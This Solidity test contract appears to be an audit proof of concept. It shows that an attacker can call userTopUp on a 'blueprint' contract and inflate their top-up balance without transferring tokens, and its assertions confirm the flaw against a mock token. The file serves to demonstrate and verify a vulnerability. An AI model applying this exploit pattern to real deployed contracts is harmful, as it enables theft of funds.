// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal admin setup: enable the mock token as a payment token.
        blueprint.addPaymentAddress(address(mockToken));

        // Attacker attempts to inflate userTopUpMp without transferring tokens.
        bytes memory data = abi.encodeWithSignature(
            "userTopUp(address,uint256)",
            address(mockToken),
            1
        );

        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(data);

        assertTrue(ok, "userTopUp did not succeed without transfer");
        assertEq(
            blueprint.userTopUpMp(attacker, address(mockToken)),
            1,
            "top-up mapping not inflated"
        );
    }
}
